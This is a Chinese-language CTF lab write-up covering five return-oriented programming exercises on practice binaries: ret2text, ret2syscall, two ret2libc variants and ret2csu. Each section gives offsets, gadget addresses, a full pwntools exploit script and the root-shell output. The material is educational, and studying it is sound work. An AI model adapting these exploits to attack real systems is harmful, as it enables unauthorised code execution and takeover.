# ROP 攻击实验 Writeup

> 平台：Ubuntu 24.04（WSL2，i386 + amd64 多架构）
> 工具：pwntools 4.15.1 / gdb 15.1 / ROPgadget 7.7 / gcc-multilib
> 题目来源：CTF-Wiki 经典栈溢出靶场（bamboofox）+ hitcon level5（中级 ROP）
> 仓库：https://github.com/Z-TianX/rop

---

## 0. 前置知识

- **栈溢出**：`gets`/`read` 等函数不检查长度，输入覆盖返回地址，函数 `ret` 时跳到攻击者指定位置。
- **偏移**：从缓冲区起始到返回地址的字节数 = 缓冲区大小 + 保存的 ebp/rbp + 对齐填充。
- **32 位 cdecl**：参数全部压栈，顺序为 `返回地址 → 参数1 → 参数2 ...`。
- **64 位 System V**：前 6 个参数走 `rdi, rsi, rdx, rcx, r8, r9`。
- **保护机制**：NX（栈不可执行，逼迫复用代码）、Canary（栈保护字）、No PIE（代码地址固定）、ASLR（libc 基址随机）、Partial RELRO（GOT 可写）。

五个实验的保护配置均为：**NX 开启、无 Canary、No PIE**。

---

## 1. ret2text

### 保护与漏洞
32 位 ELF，`gets(buf)` 溢出，`buf[100]`，偏移 `0x6c+4 = 112`。

### 思路
程序 `secure()` 内部本就有 `system("/bin/sh")`：
```
0x804863a:  movl $0x8048763,(%esp)   ; "/bin/sh"
0x8048641:  call system@plt
```
直接把返回地址覆盖为 `0x804863a`，绕过原来的随机数判断。

### EXP
```python
from pwn import *
io = process('./ret2text')
io.recvuntil(b'anything?\n')
io.sendline(b'A' * 112 + p32(0x804863a))
io.interactive()
```

### 结果
```
PWNED_RET2TEXT
uid=0(root) gid=0(root) groups=0(root)
```

**小结**：最简单，但要求程序内恰好有 `system("/bin/sh")`，场景极少。

---

## 2. ret2syscall

### 保护与漏洞
32 位**静态链接** ELF（`rop`），`gets` 溢出，偏移 112。程序内有 `/bin/sh` 但没有 system。

### 思路
不依赖 libc，直接用 `int 0x80` 触发系统调用。32 位约定：`eax`=调用号，`ebx/ecx/edx`=参数。`execve` 调用号 `0xb`，参数 `ebx="/bin/sh"`, `ecx=0`, `edx=0`。

Gadget（ROPgadget 获取）：
```
pop eax ; ret                 = 0x080bb196
pop edx ; pop ecx ; pop ebx ; ret = 0x0806eb90
int 0x80                      = 0x08049421
"/bin/sh"                     = 0x80be408
```

### EXP
```python
from pwn import *
io = process('./rop')
io.recvuntil(b'do?\n')
payload = flat([
    b'A' * 112,
    0x080bb196, 0xb,                    # eax = 11 (execve)
    0x0806eb90, 0, 0, 0x80be408,        # edx, ecx, ebx="/bin/sh"
    0x08049421                          # int 0x80
])
io.sendline(payload)
io.interactive()
```

### 结果
```
PWNED_RET2SYSCALL
uid=0(root) gid=0(root) groups=0(root)
```

**小结**：理解系统调用底层；局限是必须 gadget 齐全，且仅 32 位。

---

## 3. ret2libc1

### 保护与漏洞
32 位动态 ELF，`gets` 溢出，偏移 112。程序**已有** `system@plt` 和 `/bin/sh`。

### 思路
跳 `system@plt`，栈上按 cdecl 放参数：`system@plt → 假返回地址 → /bin/sh`。

```
system@plt = 0x08048460
"/bin/sh"  = 0x8048720
```

### EXP
```python
from pwn import *
io = process('./ret2libc1')
io.recvuntil(b'RET2LIBC >_<\n')
payload = b'A' * 112 + p32(0x08048460) + p32(0xdeadbeef) + p32(0x8048720)
io.sendline(payload)
io.interactive()
```

### 结果
```
PWNED_RET2LIBC1
uid=0(root) gid=0(root) groups=0(root)
```

**小结**：ret2libc 入门；前提是程序自带 `/bin/sh`。

---

## 4. ret2libc3（GOT 泄露）

### 保护与漏洞
32 位动态 ELF，**没有** `/bin/sh`、没有 system。需要泄露 libc。

### 思路
libc 基址被 ASLR 随机，但内部偏移固定。两阶段：
1. 调 `puts` 打印 `__libc_start_main@got`，泄露真实地址 → 减去 libc 内偏移得基址 → 算 system 和 `/bin/sh`。
2. 返回 main 二次溢出，调 `system("/bin/sh")`。

关键值：
```
puts@plt              = 0x8048460
__libc_start_main@got = 0x804a024
main                  = 0x8048618
偏移（第 1 轮）        = 112
偏移（第 2 轮）        = 104   # 返回 main 后栈对齐变化，差 8
libc 偏移（glibc 2.39 i386）：
  __libc_start_main = 0x24cf0
  system            = 0x50420
  "/bin/sh"         = 0x1c3de8
```

### EXP
```python
from pwn import *
context.arch = 'i386'
e = ELF('./ret2libc3', checksec=False)
libc = ELF('/lib/i386-linux-gnu/libc.so.6', checksec=False)

puts_plt = e.plt['puts']
lsm_got = e.got['__libc_start_main']
main = e.symbols['main']

io = process('./ret2libc3')
io.sendlineafter(b'Can you find it !?',
    flat([b'A'*112, puts_plt, main, lsm_got]))
leak = u32(io.recv(4))

base = leak - libc.symbols['__libc_start_main']
system = base + libc.symbols['system']
binsh = base + next(libc.search(b'/bin/sh'))

io.sendlineafter(b'Can you find it !?',
    flat([b'A'*104, system, 0xdeadbeef, binsh]))
io.interactive()
```

### 结果
```
leak(__libc_start_main) = 0xf7ce3cf0
libc_base               = 0xf7cbf000
system                  = 0xf7d0f420
"/bin/sh"               = 0xf7e82de8
PWNED_RET2LIBC3
uid=0(root) gid=0(root) groups=0(root)
```

**小结**：真实 pwn 中最常见的 ret2libc；核心是"泄露一个 libc 地址当标尺"。libc 版本必须与运行时一致。

---

## 5. ret2csu（Hitcon level5，中级 ROP）

### 保护与漏洞
64 位 ELF，Partial RELRO、无 Canary、NX、No PIE(0x400000)。
`read(0, buf, 512)` 溢出，`buf[128]`，偏移 `0x80+8 = 0x88`。
程序里**没有** `pop rdx; ret`，无法常规控制 `rdi/rsi/rdx`。

### 原理：复用 `__libc_csu_init`
两段 gadget（该二进制实测）：
```
0x40061a:  pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
0x400600:  mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
           add rbx,1; cmp rbx,rbp; jne 0x400600
           add rsp,8; pop rbx; ...; pop r15; ret
```
设 `rbx=0, rbp=1` → 只调一次就跳出循环；
`r12`=函数指针表，`r13→rdx`、`r14→rsi`、`r15d→edi`。

**坑点**：`edi` 只有 32 位，libc 的 `/bin/sh`（0x7f...）会被截断，所以把 `/bin/sh` 写进低地址 bss（`0x601040`）。

### 攻击链（三段）
1. `write(1, write@got, 8)` 泄露 write 真实地址 → 算 libc 基址和 execve。
2. `read(0, bss, 16)` 把 execve 地址和 `/bin/sh` 写入 bss。
3. `execve(bss+8)` 即 `execve("/bin/sh", 0, 0)`。

每段 csu 调用后补 `0x38` 字节填充，跨过 gadget 尾部的 `add rsp,8` + 6 次 pop。

### EXP（与 CTF Wiki《中级 ROP》页面示例一致）
```python
from pwn import *
import time
context.arch = 'amd64'
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
e = ELF('./level5', checksec=False)
sh = process('./level5')

write_got, read_got = e.got['write'], e.got['read']
main_addr, bss = e.symbols['main'], e.bss()
csu_front, csu_end = 0x400600, 0x40061a

def csu(rbx, rbp, r12, r13, r14, r15, last):
    p = b'a'*0x80 + b'b'*8
    p += p64(csu_end) + p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    p += p64(csu_front) + b'a'*0x38 + p64(last)
    sh.send(p); time.sleep(1)

sh.recvuntil(b'Hello, World\n')
csu(0, 1, write_got, 8, write_got, 1, main_addr)       # write 泄露
write_addr = u64(sh.recv(8))
base = write_addr - libc.symbols['write']
execve_addr = base + libc.symbols['execve']

sh.recvuntil(b'Hello, World\n')
csu(0, 1, read_got, 16, bss, 0, main_addr)              # read 写 bss
sh.send(p64(execve_addr) + b'/bin/sh\x00')

sh.recvuntil(b'Hello, World\n')
csu(0, 1, bss, 0, 0, bss+8, main_addr)                  # execve
sh.interactive()
```

### 结果
```
write = 0x7cfac811c7f0  libc_base = 0x7cfac8000000  execve = 0x7cfac80eeff0
PWNED_LEVEL5
uid=0(root) gid=0(root) groups=0(root)
```

**小结**：ret2csu 解决了 64 位 gadget 不足的问题。与 ret2libc3 同链路（泄露→算基址→调用），但参数传递方式不同。

---

## 6. 总结对比

| 实验 | 前提 | 核心手法 |
|---|---|---|
| ret2text | 程序内有 system("/bin/sh") | 返回地址直接跳过去 |
| ret2syscall | gadget 齐全、32 位 | 栈设寄存器 → int 0x80 |
| ret2libc1 | 程序有 system@plt + /bin/sh | 栈上传参跳 system |
| ret2libc3 | 有 puts 可泄露 | GOT 泄露 → libc 基址 → system |
| ret2csu | 有 `__libc_csu_init` | 复用 gadget 控参数 → execve |

**主线**：栈溢出 → 劫持返回地址 → 执行目标代码 → 拿 shell。
从 32 位栈传参过渡到 64 位寄存器传参，从"程序内现成代码"过渡到"动态定位 libc"。

**防护对照**：NX 阻止 shellcode → ROP；Canary 阻断溢出；PIE/ASLR 迫使泄露；RELRO 限制 GOT 改写。
